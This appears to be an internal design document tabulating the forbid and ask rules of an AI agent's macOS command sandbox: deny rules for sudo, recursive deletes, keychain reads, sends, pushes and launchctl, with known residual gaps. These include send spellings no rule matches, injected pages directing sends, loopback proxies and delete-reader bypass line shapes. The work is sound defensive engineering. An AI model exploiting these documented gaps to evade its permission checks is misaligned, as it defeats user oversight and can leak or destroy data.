# S1 rule table (v0.1.66, first item)

The plan's "Decided (2026-11-30): S1" (`docs/plans/2026-11-29-0165-plan.md:408`) asks for this table before any code: every forbid and ask rule, what it guards, and what holds it inside the sandbox today. Rules that only repeat the kernel go. Rules that guard what the sandbox can't hold stay and are named. A short list of plainly dangerous commands stays as a courtesy refusal.

Every citation is `FILE:LINE` on main at `97620951d` (#1040's merge), plan citations included, except `TP`, `CS` and `CG`, which are at #1052's final head (`4502efad8`), where the launchd gap fix moved them. This is a doc: nothing here changes behaviour. The PRs it implies are named S1-R1 to S1-R7, so they don't collide with the plan's own R5 (plan `:207`). They are counted at the end and come after this table merges. Round 1 of the #1041 review (the cloud audit, an internal max review, and the user's decisions below) is folded in.

## The user's decisions (2026-11-30, #1041 round 1)

- **U1, sends inside the sandbox:** "I accept the residual gap for sends inside the sandbox as the audit described it, and I want holding sends at the proxy by destination looked at as a later design."
  - The gap, plainly: after S1-R3 and S1-R4, a command that sends in a spelling the seven send rules don't match runs online with no card in the default mode (for example, a send through `sort`'s compress-program option).
  - What still holds: the network cut after outside content, where it applies (§4), and the proxy's refusal of a site seen only in outside content (`PX:303`).
  - So the gap is mainly the model sending work-folder data on its own. An injected page directing a send is held only as far as the outside-only refusal reaches, and that has three documented holes:
    - a host spelled so no reader sees it is `unknown` and passes (`server/services/net_policy.py:38`);
    - a restart forgets the record (`server/services/net_policy.py:35`);
    - an unannounced local proxy on loopback is reachable (`PX:28`).
  - S1-R7 carries this wording, holes included, into `SECURITY.md`.
  - Holding sends at the proxy by destination is a later design item, not a v0.1.66 build.
    - For that design (the cloud audit): a local VPN or proxy client on loopback is reachable from the sandbox (`PX:28`). Such clients are common, so a destination rule at Arslan's proxy doesn't cover traffic that goes around it.
  - **Re-confirmed (2026-12-01), with the scope above:** "Still accept, on one condition: S1-R4 does not delete the option-command table or the launcher-argument reading until the proxy-by-destination design exists. Those are the two fixes v0.1.65 just shipped. With them kept, the gap stays as it is today instead of growing."
    - The two fixes are #1027's; see S1-R4's size and note 7.
- **U2, the nine rows the first draft left open:** "The nine open rows all keep asking under Full access in v0.1.66; revisit them with the card recount."
  - They are `apple-events`, `shortcuts`, `force-kill`, `keychain-write`, `system-settings`, `open-app`, `screen-clipboard`, `delete-outside` and `outside-reach`.
  - "Open" was a reading of property 3: its parenthesis (sending, publishing, pushing; money, writes that run later) gives examples, not a boundary (plan `:412`).

## Abbreviations

| Short | File |
|---|---|
| TP | `server/services/terminal_policy.py` |
| SG | `server/services/shell_grammar.py` |
| ST | `server/services/shell_text.py` |
| CG | `server/orchestrator/command_gate.py` |
| SB | `server/services/sandbox_profile.py` (the SBPL base every commands profile is built on) |
| CS | `server/services/command_sandbox.py` (the commands profile and the outside floor) |
| RL | `server/services/run_later.py` |
| PX | `server/services/sandbox_proxy.py` |
| PM | `server/services/permissions.py` |
| HR | `server/services/hard_rules.py` |
| AP | `server/services/approvals.py` |
| CP | `server/services/command_policy.py` (ssh_run's own gate) |
| K2 | `tests/server/sbx/test_sbx2_kernel.py` |
| K3 | `tests/server/sbx/test_sbx3_outside_reach.py` |

## What holds a command today, in short

**Inside the sandbox** (`CS:530`, built on `SB:143`):
- The profile denies by default (`SB:184`).
- Writes go only to the writable roots: the work folder, the run's temp and Arslan's command cache (`SB:195`, `CS:88`).
  - The user's allowed folders are a writable root in `commands_profile(allowed=…)`, but they **aren't wired on main**: the executor passes no `allowed=` (`server/services/terminal_exec.py:389`). An allowed folder can't be or hold home (`CS:494`–`CS:501`), but when S4b wires them, `delete-outside` is revisited for any allowed folder (note 6 below).
- The user's caches are never written (`CS:635`). The run-later names are held even inside the work folder (`CS:657`, `CS:660`, `RL:59`, `RL:108`).
- Arslan's own data and keys, the user's credentials and browser profiles (`CS:320`, `CS:335`), and other apps' private data (`CS:411`) are closed to reads and writes (`SB:227`).
- Signals reach only the same sandbox (`SB:186`).
- The base allows one mach service, FSEvents (`SB:138`, `SB:206`). The commands profile adds the certificate trust service, but only in proxy mode and only under the user's setting (`CS:672`).
- Preference writes (`SB:224`) and Apple events (`SB:223`) are denied. launchd answers on a channel of its own, which no service rule covers: its own check refuses a sandboxed `bootstrap` (`K2:88`), and the commands profile never starts `launchctl` (`CS:674`, #1052). See `login-items`. **What holds `launchctl` in each profile** (v0.1.66, measured on 27.2.1 on the throwaway label, `tests/server/test_launchctl_exec_deny_0166.py`): commands and plugin hooks, the exec deny (#1052; hooks share the commands profile and aren't measured on their own); the outside floor, the same deny for a run with no click on its own card, and nothing after the user's click (their decision); computation (`run_python`), its own `deny process-exec` but for its interpreter; an MCP server's, the same exec deny since the per-profile follow-up (before it, `/bin/launchctl disable` changed launchd's list from there, as the program, through `env`, or through a link in a granted folder; a copy was killed by AMFI); git's view runs only git (not measured), and `ssh_run`'s local ssh profile is network-only, with no exec deny: the fixed invocation holds it (`-F /dev/null`, a fresh HOME, `BatchMode=yes`, fixed options, an address for the host, an allowed remote command), so ssh starts nothing locally. The #1075 follow-up measured a renamed link and a `#!/bin/launchctl` script in the commands and MCP profiles, each with its control, and an MCP server's `open` of a throwaway app (no launch). A direct libxpc client stays open in every profile (#1052's named gap). The deny stays per preset; moving it into the shared base is a cleanup for later. The device list is short (`SB:198`).
- No terminal but its own (v0.1.66, #1067 and its follow-up): another terminal's `/dev/ttysN` and the BSD ptys are closed to reads, writes and ioctl, by the exact operations (their metadata stays readable). `/dev/ptmx` is open, and a `/dev/ttysN` only under the `com.apple.sandbox.pty` extension seatbelt grants the pty's creator, so a pty the command opens works (Python's `pty`, `expect`: measured) and a pty another sandboxed command holds stays closed (measured). Before #1067, a command with no card could read another terminal's input, write escape sequences into it, and `stty -f` it (measured). `/dev/tty` gives a command nothing: it starts in a new session (hooks and git's view too). Serial devices and the console stay readable, with no write or ioctl, and opening one doesn't make it the command's terminal under the profile (measured: outside the sandbox it does). Plugin hooks share this profile; the generated-Python and MCP presets closed the ptys already (#666). For act mode the question from #1065 round 1 (keep ttysN?) is answered: only its own. **Outside the sandbox** (the user's decision, 2026-12-02, "same rule as launchctl"): the outside floor for a run with no click on its own card (`CS:885`'s condition) denies another terminal's `/dev/ttysN` and the BSD ptys by the exact operations, keeps their metadata, and opens `/dev/ttysN` only under the pty extension, as in the sandbox (`tests/server/sbx/test_floor_terminals_0166.py`). Before it, such a run read and wrote another terminal and `stty -f` adopted and revoked it (measured). A clicked run still reaches the terminals directly. No floor, the clicked one included, issues the pty extension (pty class only; #1079 round 2).
- Processes can be started and forked freely (`SB:185`).

**What the kernel tests measure:**
- K2 runs on the default-deny base (`tests/server/sbx/harness.py:21`), not on `commands_profile` itself.
- Refused keychain, pasteboard, window server, TCC, LaunchServices and Shortcuts lookups are measured (`K2:22`, `K2:46`), as are refused preference writes (`K2:66`), launchd's refusal of a `bootstrap` (`K2:88`, that verb only), Apple events (`K2:241`), external signals (`K2:167`) and device writes (`K2:313`).
- That these holds survive in the product profile is by inspection: `commands_profile`'s additions are file rules, the trust service and, since #1052, the `launchctl` exec deny (measured in `tests/server/test_launchctl_exec_deny_0166.py`).
- `K2:141` checks a synthetic protected path (`tests/server/sbx/harness.py:34`).
- The macOS CI job runs them, with strict xfails and pinned counts (`.github/workflows/ci.yml:292`).

**The network inside:**
- Offline mode allows no network (`SB:225`).
- Online mode allows TCP to the proxy, and to loopback except Arslan's own ports and the system proxies' (`SB:210`, `CS:607`). There is no DNS and no UDP (`tests/server/sbx/test_sbx_service_allowlist.py:23`, `:97`).
- The proxy refuses local and non-public destinations (`PX:300`) and a site seen only in outside content (`PX:303`).
- It speaks CONNECT to any port (`PX:15`), and a LAN device the user trusts is reached directly (`PX:394`). So a public upload, mail server or ssh host is reachable.
- So is an unannounced local proxy on loopback (Tor, `ssh -D`; `PX:28`).
- **The proxy is not the guard of a public upload: the card is.**

**Outside the sandbox:**
- A command runs outside when the user clicks its outside card, under the conversation's stored outside grant, or when the sandbox is off or can't start.
- There it runs under the outside floor (`CS:843`), an allow-default profile (`CS:861`). The floor denies only Apple events (`CS:862`), the network when offline (`CS:864`), Arslan's own data and keys (`CS:866`), the skill and plugin folders, and, for a run with no click on its own card, launching `launchctl` (`CS:885`, `CG:645`; #1052). It holds the run-later names only for a run under the grant with no click on its own card (`CS:879`, `CS:881`).
- **Where seatbelt can't start, there is no floor at all:** `outside_wrapper` returns None and the command runs with no profile (`CS:896`). Its card is the `unsandboxed:*` card (`AP:573`), which "In this conversation" can store as a grant (`AP:512`).
- An approved plain `osascript` or `shortcuts run` runs with no wrapper (`server/services/task_service.py:465`, `CG:248`).

**Full access today:**
- It answers with no card a command with no layer ② rule, including its outside card and its `unsandboxed:*` card (`PM:785`, `PM:797`).
- Every forbid and once-only rule is never automatic (`HR:284`, read outside `HR:299`).
- Unlike "Ask only when risky", it has no fallback to "Ask every step" when the work folder holds home or the sandbox is off (`PM:701`, against `PM:768`; `CG:36`).
- Outside the sandbox under Full access, the reader is the only guard (plan `:415`).

## How to read the table

**Verdict** (what a rule does inside the sandbox):
- **go:** the kernel already holds it there. **A go rule keeps asking outside the sandbox until S1-R6 lands and the user's U2 revisit.** Under a stored outside grant there is no per-command click today (`CG:709`, `CG:756`), so until S1-R6 the rule is that command's only card outside.
- **router:** the kernel holds it inside, so the command can't work there. The reader recognising it sends the command straight to the leave-sandbox card. A miss costs nothing: the command just fails inside. So this use needs no every-spelling promise.
- **stay-and-name:** it guards what neither the kernel nor the proxy holds.
- **courtesy:** on the short refuse list, refused with a clear message.

**Full access under S1** (property 3, with U2):
- **keeps:** it still asks;
- **refuses:** on the short refuse list;
- **loses:** the every-spelling promise is what goes.

"Not measured" means no kernel test exercises that effect. The reasoning is in the row, and it is not evidence.

## 1. Layer ①: forbid (refused before any card, in every mode)

The text patterns are in `_FORBID` (`TP:77`). The same keys are read again on parsed words in `_named_rules` (`TP:936`). `_forbid` (`TP:1577`) applies both, and the gate refuses before any card (`CG:658`).

| Rule | What it guards | Inside the sandbox today | Outside, and Full access, today | Verdict | Full access under S1 |
|---|---|---|---|---|---|
| `keychain-secrets` `TP:78`, `TP:963` | Passwords read out of the keychain | **Kernel.** Keychain services are refused (`K2:32`, `K2:46`) and `~/Library/Keychains` is closed (`CS:335`). | Nothing but this rule. The floor leaves credentials open on purpose (`CS:843`). | courtesy | refuses |
| `arslan-keys` `TP:81` | Arslan's own secret, updater and signing keys | **Kernel** (`CS:320`, `SB:227`) | The floor closes them (`CS:866`), **but only where seatbelt starts**. Where it can't, the command runs with no profile (`CS:896`). Full access answers that `unsandboxed:*` card (`PM:785`, `PM:797`), and so does a stored grant (`AP:512`, `AP:573`). This is #1019's case too (§5). | **courtesy** | refuses |
| `sudo` `TP:85`, `TP:961` | Running as root | A root process keeps its seatbelt profile. Not measured for sudo. | Nothing but this rule. | courtesy | refuses |
| `wipe-root` `TP:88`, `TP:975`, payloads `TP:1567` | A recursive delete of `/` | **Kernel** outside the writable roots (`SB:195`). It still deletes the work folder and the run temp. | Nothing but this rule. | courtesy | refuses |
| `wipe-home` `TP:89`, `TP:976` | A recursive delete of home | **Kernel** outside the writable roots. Where a writable root holds home, all of home but the closed paths is writable. | Nothing but this rule. | courtesy | refuses |
| `macos-roots` `TP:90`, `TP:977` | A recursive delete of a system folder | **Kernel** (`SB:195`) | SIP holds `/System`, `/bin`, `/sbin` and most of `/usr`. `/Users`, `/Applications`, `/Library` and `/opt` are not held. | courtesy | refuses |
| `raw-disk` `TP:91`, `TP:94`, `TP:986` | Erasing or overwriting a disk | **Kernel** for devices (`SB:198`; `K2:313`). diskutil's daemon isn't allowed (`SB:206`); not measured for diskutil. | Erasing an external disk needs no root. Nothing but this rule. | courtesy | refuses |
| `fork-bomb` `TP:95` | Freezing the Mac | **Nothing:** process-fork is allowed (`SB:185`) and there is no process limit. | Nothing. | **stay-and-name** (a refusal) | refuses |
| `kill-all` `TP:96`, `TP:990` | Killing every process | **Kernel** (`SB:186`; `K2:167`) | Nothing but this rule. | courtesy | refuses |
| `shutdown` `TP:97`, `TP:992` | Shutting down or restarting | It needs root. launchd answers on its own channel, which no service rule covers, and `launchctl` doesn't start in the sandbox since #1052. Not measured. | It needs root, which `sudo` refuses. Not measured. | courtesy (cheap, plainly dangerous) | refuses |
| `trash` `TP:136`, `TP:973`, `TP:985` | A permanent delete from the Trash (SMART-8: the user's own act) | **Kernel**, unless a writable root holds home. | Nothing but this rule. | courtesy | refuses |

## 2. Refused before any card, besides layer ①

| Rule | What it guards | Inside the sandbox today | Outside, and Full access, today | Verdict | Full access under S1 |
|---|---|---|---|---|---|
| `empty`, `too-long` `TP:1627`, `TP:1629` (`TP:57`) | An input check: no command, or more than 8,000 characters | n/a | n/a | an input check. `too-long` is the reader's limit and can be revisited once the reader shrinks. | as today |
| `heredoc-in-substitution` `TP:2239`, `CG:662` | A card showing text as data while part of it runs (bash 3.2 ends the `$( … )` early) | Refused with no card | Refused with no card | **stay-and-name.** Under S1 the card is the boundary and must not misstate what runs (plan `:419`). | refuses |
| `jxa` `TP:2245`, `CG:669` | JXA, which bridges to Objective-C | **Kernel** (`SB:223`). The refusal explains why. | The floor denies Apple events (`CS:862`), but only where seatbelt starts. Where it can't, a JXA call would otherwise reach its `apple-events` card. | **go**, as an error hint, not a rule. Where seatbelt can't start, the `apple-events` card still asks. | `apple-events` keeps (U2) |
| Sub-session refusal `CG:690` | A sub-session's command leaving the sandbox, or running where no sandbox starts | n/a (refused) | Refused | **stay-and-name** (SUB5c: its own folder only) | as today |

## 3. Layer ②: this time only (a card each time; no grant; Full access still asks)

The text patterns are in `_ASK` (`TP:195`). The word rules are in `_named_rules` (`TP:936`). They are collected by `_layer_two` (`TP:1605`) into `ONCE_ONLY_RULES` (`TP:319`). Inside the sandbox each still shows a card today (`CG:743`, `CG:819`), except `unreadable` alone (`CG:317`) and `outside-reach`, which is read only outside (`TP:1617`).

| Rule | What it guards | Inside the sandbox today | Outside, and Full access, today | Verdict | Full access under S1 |
|---|---|---|---|---|---|
| `send-mail` `TP:200`, `TP:995` | Sending email | **Nothing holds the send:** CONNECT goes to any public host and port (`PX:15`). A local sendmail is held by its maildrop write, which isn't in a writable root (by inspection). | This card only. | **stay-and-name** (sends data out; the U1 gap applies) | **keeps** |
| `send-message` `TP:202`, `TP:997` | Sending a message or a post | Nothing (public hosts pass). | This card only. | **stay-and-name** | **keeps** |
| `upload` `TP:203`, `TP:211`, `TP:225`, `TP:226`, `TP:999`, `TP:1059` | Sending data to a website or a cloud | Nothing. The proxy refuses only non-public and outside-only sites (`PX:300`, `PX:303`). | This card only. | **stay-and-name** | **keeps** |
| `remote-shell` `TP:230`, `TP:237`, `TP:1000` | A shell on another machine, or a raw socket that sends | Port 22 is allowed only in port-22 mode, which is ssh_run's, not proxy mode (`SB:218`). A public host and port is reachable through CONNECT (`PX:15`). | This card only. | **stay-and-name** | **keeps** |
| `git-push` `TP:238`, `TP:1004` | Publishing to a remote repository, and the CI files it sends (HR-2b) | Nothing. | This card only. | **stay-and-name** | **keeps** |
| `publish` `TP:240`, `TP:1010` (`TP:696`, `TP:711`) | Publishing a package or deploying | Nothing. | This card only. | **stay-and-name** | **keeps** |
| `secret-write` `TP:270` (`TP:718`) | Setting a secret that CI or production reads | Nothing. | This card only. | **stay-and-name** | **keeps** |
| `apple-events` `TP:197`, `TP:993` | Driving other apps (which can send, delete or buy) | **Kernel** (`SB:223`; `K2:241`). **Its inside card is the only route to the bare run:** a plain osascript can't ask to leave (`CG:703`), and an approved one runs with no wrapper only on the user's own click (`CG:858`, `CG:248`). | Bare run, or no floor where seatbelt can't start. | **router. Not in S1-R1:** its card *is* the leave-sandbox click and must say which app and what it does. | **keeps** (U2) |
| `shortcuts` `TP:198`, `TP:994` | Running one of the user's Shortcuts | **Kernel** (`K2:25`, `K2:46`). The same route as `apple-events`. | As `apple-events`. | **router. Not in S1-R1.** | **keeps** (U2) |
| `force-kill` `TP:283`, `TP:991`, `TP:1019` | Force-quitting other programs | **Kernel** (`SB:186`; `K2:167`). K3's `kill` and `killall` follow-ups (`K3:178`) are strict xfail. | This card only. | **go** | **keeps** (U2) |
| `login-items` `TP:286`, `TP:1020` | launchd jobs, `defaults write` and crontab: changing how the Mac starts | **Kernel** for preferences (`K2:66`) and LaunchAgents (`CS:660`). **launchd, per verb** (corrected 2026-12-01, the launchd gap): `bootstrap` is held by launchd's own check (`K2:88` measures only this verb); start, stop, kill, setenv, unsetenv, submit, asuser, and remove or bootout of the user's own jobs, by launchd's own check (measured 2026-12-01); kickstart, `unload -w` and config are **not measured**; `disable` and `enable` were held by **nothing** in v0.1.65 (they change launchd's disabled-services list from inside the sandbox), and by the **kernel** since #1052, which never starts `launchctl` in the sandbox; any other executable named `launchctl` (Xcode's simulator runtimes ship some), by the same deny; a copy under another name, by code signing on macOS 27.2.1, and **assumed open** on macOS 11–12, before launch constraints (macOS 13); a direct libxpc client is **open, assumed reachable** (the user's decision, 2026-12-01). crontab is **not measured**, and may never be measurable here: the spool row is strict xfail because the allow-default control is already refused (`K3:52`, `K3:62`). | The floor holds LaunchAgents only for a grant run with no click (`CS:881`). It never starts `launchctl` for any run without the commands profile and with no click on its own card: a stored grant, Full access's yes, or the sandbox setting off (`CS:885`, `CG:645`; the user's decision, 2026-12-01). Where seatbelt can't start there is no floor, and nothing holds it. Not held: `open` of a `.command` file (Terminal runs it, not measured), and `brew services`' LaunchAgent file under Full access. So `launchctl` inside `make`, `npm run`, `pytest`, `uv run`, `go run` or `brew services`, which the reader doesn't see, is held there too. The cost: under Full access, a script that really needs `launchctl` fails at that step and needs the user's click. | **router** for launchd and `defaults`. **stay for crontab**, the realistic branch. | **keeps** (writes that run later) |
| `keychain-write` `TP:288`, `TP:969` | Changing the keychain, including adding a trusted certificate | **Kernel** (`K2:32`, `CS:335`) | This card only. | **router** | **keeps** (U2) |
| `system-settings` `TP:289`, `TP:1022` | Network, privacy, power and security settings | **Kernel** (TCC `K2:30`; configd `K3:97`; most of the rest needs root) | This card only. | **router** | **keeps** (U2) |
| `open-app` `TP:295`, `TP:1025` | Opening an app, a script or a link, which runs outside any sandbox | **Kernel** (LaunchServices `K2:23`, `K2:46`) | This card only. | **router** | **keeps** (U2) |
| `screen-clipboard` `TP:299`, `TP:1031` | Reading the screen or the clipboard | **Kernel** (pasteboard `K2:28`, window server `K2:29`) | This card only. | **router.** B4 (a screenshot with no card) is really a rule about this leave-sandbox click; see S1-R1. | **keeps** (U2) |
| `protected-write` `TP:301`, `TP:1007`, `TP:1034`; after a `cd` `TP:1477`; by a script `TP:1599` | Shell startup files, SSH and credential files, LaunchAgents, other agents' settings | **Kernel only for** the credential list (`CS:335`), LaunchAgents (`CS:660`) and run_later's exact agent names (`RL:68`). Where a writable root holds home, these are writable inside and this rule is their only guard (run_later says so itself, `RL:40`; the names are in `TP:1689`): shell startup files (`TP:185`); `~/.gitconfig` and `git config --global` (`TP:188`, `TP:305`); `~/.config/git/config` and `~/.config/fish` (`TP:186`, `TP:1695`); `~/Library/Application Support/Claude/`, `~/.continue/` and `~/.hermes/` (`TP:191`); and the rest of `~/.claude`, `~/.codex`, `~/.cursor` and `~/.gemini` beyond run_later's exact names and the credential files (`RL:68`, `CS:343`, `TP:1691`). | This card only. | **stay-and-name** until S1-R2 makes the kernel hold every name listed here. Then **go**. | **keeps** (most are writes that run later) |
| `delete-outside` `TP:1256`, `TP:1275`, `TP:972`, `TP:984`; after a `cd` `TP:1477` | Deleting outside the work folder | **Kernel** where no writable root holds home (`SB:195`); this is run 766's card (plan `:415`). **Where a writable root holds home**, a path under `/` or `~` (`TP:1245`) is writable, and inside the sandbox the delete is permanent: the Trash is used only outside (`server/services/delete_to_trash.py:8`). Today it asks even under Full access (`HR:284`), and Full access has no ask-every-step fallback (`PM:701`). Deleting inside the work folder has no rule. | This card only (outside, allowed deletes go to the Trash). | **go only where no writable root holds home; stays otherwise.** As built (S1-R1 and its follow-up): go only for one plain name under the run's temp folder or the commands cache, read word by word as the shell reads it, with no trailing slash (`rm -rf link/` removes a link's target on macOS), no `cd`/`pushd`/`popd` in the line, and the whole temp folder only as a line's one command. **Backed by the kernel until S4b:** the reading is a second line; today the only writable place a link can reach is the work folder. The S4b revisit list also holds: a temp folder deleted and recreated mid-line in a way the reading misses (root_pin checks only at the start); a line the reader refuses, which runs offline with no card (`builtin "cd" … && rm -rf x`); a move out of an allowed folder into the work folder, then a delete there (`mv /zz/allowed/x ./y && rm -rf ./y`); and an archive unpacked into the work folder, then a change into it (`tar -x -f a.tar && cd l && rm -rf x`). **Revisit before allowed folders reach the wrapper (S4b):** a delete in the work folder through a link into an allowed folder shows no card today (the delete rule doesn't flag the work folder), and only the kernel holds it, because no allowed folder is writable from the wrapper yet. | **keeps** (U2) |
| `outside-reach` `TP:1279`, `TP:1322` | open, at, batch, launchctl, shortcuts, networksetup and tccutil asking macOS to act outside the sandbox | **Never shows a card inside, except for launchctl:** it is read only outside (`TP:1617`), except launchctl, which reads the same inside since #1052. The kernel refuses the other programs' services inside (`K2:46`, `K3:97`) and never starts `launchctl` (#1052). `K2:88` measures only launchd's `bootstrap`; see `login-items`. `at` and `batch` are not measured inside (`K3:49`, strict xfail). | It makes at, batch, launchctl and open ask outside, Full access included (`PM:797`). | **Out of S1-R1's reach** (it isn't read inside). Outside it stays: `at`, `batch` and `launchctl setenv` are writes that run later. | **keeps** |
| `unreadable` `TP:317`. Sources: `_unparseable` `TP:1134` (limits `ST:226`), `_hidden_code` `TP:1166`, `_option_command` `TP:1201` (`TP:1182`), `_not_understood` `TP:1650` (SG's refusals, e.g. `SG:688`, `SG:706`, `SG:710`, `SG:853`) | A command whose text the reader can't follow | Runs **offline** with no card (`CG:317`, `CG:750`) (**update, v0.1.66:** online with no card instead, through Arslan's proxy, reaching only approved sites (#1104), and this Mac's loopback as a command Arslan reads, minus Arslan's own ports and the Mac's proxies (#1149, the user's decision of 2026-12-04); offline where no card can follow), except: a writable root holds home (`CG:281`); "Ask every step"; an outside grant (`CG:321`); or the call asks for `network: true` (`CG:326`). **Offline is what holds sending for spellings no send rule sees.** | The main guard outside: under Full access it makes an unread command ask. | **go as a card** inside once S1-R2 holds the home case. **Stays as the offline trigger.** | **loses** (the every-spelling promise) |

## 4. The gate's other cards, and other command gates

| Rule | What it guards | Inside the sandbox today | Outside, and Full access, today | Verdict | Full access under S1 |
|---|---|---|---|---|---|
| Run-later direct forms `TP:2182`; click-lift `CG:732`, `CG:735`, `CG:810`, `CG:866` | A write into a file that runs later | **Kernel** (`CS:657`, `RL:59`; `tests/server/sbx/test_hr1_run_later_kernel.py`) | Only this reading, plus the user's click on the command's own card. | **stay-and-name** outside. Once S1-R6 gives every outside command its own click, the lift reduces to naming the file on that card. | **keeps.** The every-spelling promise goes, so under Full access an unread write stops counting as a hit (S1-R3 names this change; note 3 below). |
| `git_config` `CG:342` | The user's lift of the kernel's hold on `.git/config`, for one conversation | **Kernel** until the click | Same | **stay-and-name** | **keeps** |
| `git_include` `CG:389` | git in a repository whose include outside the work folder changed | **Kernel** plus the post-run check | Same | **stay-and-name** | **keeps** |
| `git_refused` `CG:431` | A commit after git was refused a held file | n/a | n/a | a usability card, not a guard; out of S1's scope | as today |
| `app_data` `CG:489` | Reopening one app's private data read-only for one command | **Kernel** closes it (`CS:411`); the card reopens it. | The floor doesn't close it. | **stay-and-name** | as today |
| Network after outside content `CG:160` | Sending data out after the turn read outside content | **NET-a judging is on by default** (`server/services/net_policy.py:488`). The command stays online through the proxy with no card (`CG:210`–`CG:211`), and the proxy refuses a site seen only in outside content (`PX:303`). It runs offline only for a scheduled fire or with the switch off; that old path is DELETE-BY (`CG:212`). | Outside: offline unless clicked (the floor, `CS:864`). | **stay-and-name** (sending out) | **keeps** |
| NET-b pre-flight card `CG:886` | A site the command names that only outside content named | Asked before the run; on a no the command runs without that site (`CG:883`). | n/a (inside only) | **stay-and-name** (sending out) | **keeps** |
| The outside card `CG:768`; the stored outside grant (`PM:92`, `CG:709`) | Leaving the sandbox | n/a | It *is* the outside boundary. Under a stored grant there is no per-command click (`CG:756`). | **stay.** It becomes S1 property 2. The grant goes or narrows in S1-R6 (plan `:411`, `:418`). | Full access answers it for a command with no layer ② rule (`PM:797`); S1-R7 states that. |
| The no-sandbox card `CG:756`, target `unsandboxed:*` (`AP:573`), storable for a conversation (`AP:512`) | Running with no profile at all | n/a | It is the outside boundary, and Full access answers it (`PM:785`). | **stay** (property 2). S1-R6 covers its conversation grant too. | as the outside card |
| ssh_run's gate: `CP:34` (allowlist `CP:21`, `CP:25`; metacharacters `CP:29`; deny tokens `CP:31`), used at `server/registry/ssh_tools.py:70` and `:142` | What ssh_run may run on a remote host: an argv list, no shell | n/a: it runs remotely, not in Arslan's sandbox | The remote host's own permissions | **stay-and-name:** no local sandbox can hold a remote command. S1 doesn't change it. | as today |

**Other rule sources, not command text and not rated:**
- the file tools' run-later and app-data refusals and cards;
- money and the other once-only kinds (`PM:66`);
- Hands' app policy (`desktop/hands/policy.json`);
- capability approvals.

S1 doesn't change them, and `HR:80`–`HR:246` lists each with its test.

## Counts

| Group | Rows | Verdicts |
|---|---|---|
| Layer ① | 11 | 10 courtesy (`arslan-keys` among them), 1 stay-and-name (`fork-bomb`) |
| Gate refusals | 5 | 2 input checks; 2 stay-and-name (here-document, sub-session); 1 go (`jxa`, as a hint) |
| Layer ② | 19 | 7 stay-and-name (sends); 7 router; 1 go (`force-kill`); 1 go except the home case (`delete-outside`); 1 stay until S1-R2 (`protected-write`); 1 outside only (`outside-reach`); 1 go as a card but kept as the offline trigger (`unreadable`) |

The 7 router rows are `apple-events` and `shortcuts` (both outside S1-R1), `login-items` (except crontab), `keychain-write`, `system-settings`, `open-app` and `screen-clipboard`.

**Full access under S1:** 18 of the 19 layer ② rules keep asking, by property 3 and U2. Only `unreadable` loses.

## 5. The held PRs

**#1029: package runners read as commands.** **Dropped.**
- Inside the sandbox the kernel holds what a runner's command can do, except sending. Sending stays a named rule on the runner's own text, with U1's gap.
- Outside, the user's click is the boundary (property 2). Under Full access, property 3 gives up the every-spelling promise #1029 extended.
- It failed two max-review rounds (P3). What remains is the promise to restate:
  - v0.1.65's `SECURITY.md` bullet ("Two more limits of that reading") and notes say reading what runners start "comes in a later version";
  - v0.1.66 says it won't, and why (plan `:421`).
  - That is part of S1-R7.

**#1019: `arslan-store`, a command naming Arslan's data folder is refused.** **Dropped as drafted.**
- The kernel closes that folder inside (`CS:320`, `SB:227`). The outside floor closes it too where seatbelt starts (`CS:866`).
- Run 789's case (an outside card for `sqlite3` on the database) would have been refused by the floor.
- What the kernel doesn't hold is the same case as `arslan-keys`: no profile where seatbelt can't start (`CS:896`), answered by Full access or a stored `unsandboxed:*` grant. Add to that a bare osascript or Shortcut run, and a hard link.
- **A redesign comes only after a corpus row for that case.** Without it, the useful part is #1016's steering, which is not a rule.

**#1012: a url's userinfo split by white space comes off a card's reason.** **Redesigned** (P3: no third round as drafted).
- It isn't a command rule, and S1 makes the card matter more (plan `:419`).
- The redesign hides a `scheme://` url's whole authority unless it parses as a plain host, instead of extending the host grammar.
  - **Corrected (2026-12-01):** what shipped in #1042 has no host test. The userinfo up to the last `@` comes off, with `…` where the cut crossed white space (`card_purpose.shown_words`).
- It comes with the unscrubbed `args_summary` its own body lists as a follow-up.
  - **Corrected (2026-12-01):** it didn't. #1042 shipped the reason's redesign, and its `args_summary` scrub goes back to main; see Corrections, C1.

## 6. Re-estimate

In the plan's order: table → carried-over fixes only where needed → R5 → plan-mode read-only → removals → L6.

| PR | What | Max review |
|---|---|---|
| S1-R1 | **(Built: the S1-R1 PR, with run 766's note; launchctl's refusal before any card (#1052) is replaced by routing, same outcome. As built, `delete-outside` goes only for a delete inside the run's temp folder or the commands cache, written strictly literally (`"$TMPDIR/<plain names>"`, nothing in the line that sets, sources or moves), never beside a line the reader doesn't understand; a launchctl verb that acts routes out whatever else matched; and a routed card is this-time-only.)** Inside the sandbox, the **go** rules stop showing a card (`force-kill`; `delete-outside` where no writable root holds home). The **router** rules except `apple-events` and `shortcuts` go straight to the leave-sandbox card instead of a card that runs inside and fails. Lands together with run 766's note (what the sandbox refused, and what to do next), not before it. **The effect-line item** lands before S1-R1 or with it: the leave-sandbox card states what the command does in Arslan's own words (plan `:419`). Today that card leads with the model's why, and a router raises it without one. B4 is specified here as a rule about the leave-sandbox click. | yes |
| S1-R2 | The kernel holds every home-level name `protected-write` guards (`TP:185`–`TP:192`, `TP:1689`–`TP:1695`) where a writable root holds home, so `protected-write` and the home case of `unreadable` can go inside. It doesn't change `delete-outside`: ordinary home files stay writable where home is the work folder (`CG:281`), a delete inside the sandbox is permanent (`server/services/delete_to_trash.py:8`), Full access has no fallback (`PM:701`), and U2 keeps it asking. crontab stays with `login-items` (`K3:62`). | yes (kernel) |
| S1-R3 | `unreadable` stops showing a card inside, in every case after S1-R2, and stops asking under Full access (property 3). It changes nothing else: **unread commands inside keep running offline** (`CG:317`, `CG:750`; **update, v0.1.66:** they run online instead, judged by destination, #1104 and #1149), "Ask every step" still asks, and the stored-outside-grant exception (`CG:321`) stays until S1-R6. | yes |
| S1-R4 | Deleting the reader code that only served the every-spelling promise. Basis of review: **a deletion, with the bypass corpus as proof** that only the expected verdicts change, not a review of a new reader. See below. | yes, each |
| S1-R5 | `jxa`'s refusal becomes an error hint. The forbid list is otherwise the courtesy list in §1, unchanged. Small; may fold into S1-R1. | yes |
| S1-R6 | The stored outside grant and the `unsandboxed:*` conversation grant go or narrow (property 2). Design first: the plan leaves it open (`:411`, `:418`). Until then go rules keep asking outside. | yes |
